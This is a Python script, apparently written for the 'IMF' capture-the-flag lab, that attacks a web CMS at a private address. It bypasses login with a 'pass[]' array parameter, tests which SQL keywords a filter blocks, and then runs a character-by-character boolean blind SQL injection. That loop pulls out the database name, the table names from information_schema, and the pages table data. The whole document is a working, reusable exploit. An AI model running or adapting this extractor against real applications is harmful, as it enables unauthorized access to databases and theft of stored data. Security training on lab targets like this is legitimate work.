#!/usr/bin/env python3
"""IMF CTF - Blind SQLi extraction"""
import requests, re, sys, string

s = requests.Session()
s.post('http://192.168.1.113/imfadministrator/', data={'user': 'rmichaels', 'pass[]': ''})

base = 'http://192.168.1.113/imfadministrator/cms.php?pagename='

# Verify blind injection via content length difference
r_true = s.get(base + "home' AND '1'='1")
r_false = s.get(base + "home' AND '1'='2")
TRUE_LEN = len(r_true.text)
FALSE_LEN = len(r_false.text)
print(f"True len: {TRUE_LEN}, False len: {FALSE_LEN}")
assert TRUE_LEN != FALSE_LEN, "Boolean blind not working!"

# Check what keywords are blocked
keywords = ['UNION', 'SELECT', 'ORDER', 'BY', 'OR', 'AND', 'SUBSTR', 'SUBSTRING', 'ASCII', 'ORD', 'MID', 'CHAR', 'IF', 'CASE', 'WHEN']
for kw in keywords:
    # Test in a benign context
    payload = f"home' AND '{kw}'='{kw}"
    r = s.get(base + payload)
    blocked = 'Warning' in r.text or len(r.text) < FALSE_LEN - 10
    print(f"Keyword '{kw}': blocked={blocked}")

# Test if SUBSTR works in boolean context
payload = "home' AND SUBSTR('abc',1,1)='a' AND '1'='1"
r = s.get(base + payload)
print(f"\nSUBSTR test: works={len(r.text) == TRUE_LEN}")

payload = "home' AND SUBSTRING('abc',1,1)='a' AND '1'='1"
r = s.get(base + payload)
print(f"SUBSTRING test: works={len(r.text) == TRUE_LEN}")

# Test MID (MySQL alias)
payload = "home' AND MID('abc',1,1)='a' AND '1'='1"
r = s.get(base + payload)
print(f"MID test: works={len(r.text) == TRUE_LEN}")

# Test ASCII/ORD
payload = "home' AND ORD(MID('abc',1,1))=97 AND '1'='1"
r = s.get(base + payload)
print(f"ORD(MID()) test: works={len(r.text) == TRUE_LEN}")

# Test subquery
payload = "home' AND (SELECT 1)=1 AND '1'='1"
r = s.get(base + payload)
print(f"Subquery test: works={len(r.text) == TRUE_LEN}, Warning={'Warning' in r.text}")

# Test LIKE-based extraction (no SUBSTR needed)
payload = "home' AND (SELECT pagename FROM pages LIMIT 1) LIKE 'h%' AND '1'='1"
r = s.get(base + payload)
print(f"LIKE subquery test: works={len(r.text) == TRUE_LEN}, Warning={'Warning' in r.text}")

# If SUBSTR works, extract database name
print("\n=== Extracting database() ===")
def blind_extract(expr, max_len=50):
    result = ""
    for pos in range(1, max_len + 1):
        found = False
        for c in string.printable[:95]:
            payload = f"home' AND SUBSTR({expr},{pos},1)='{c}' AND '1'='1"
            r = s.get(base + payload)
            if len(r.text) == TRUE_LEN:
                result += c
                sys.stdout.write(c)
                sys.stdout.flush()
                found = True
                break
        if not found:
            break
    print()
    return result

db = blind_extract("database()", 30)
print(f"Database: {db}")

# Extract table names
print("\n=== Extracting tables ===")
tables = blind_extract("(SELECT GROUP_CONCAT(table_name) FROM information_schema.tables WHERE table_schema=database())", 100)
print(f"Tables: {tables}")

# Extract pages content for flags
print("\n=== Extracting pages data ===")
pages_data = blind_extract("(SELECT GROUP_CONCAT(pagename,0x3a,pagedata SEPARATOR 0x7c) FROM pages)", 500)
print(f"Pages: {pages_data}")
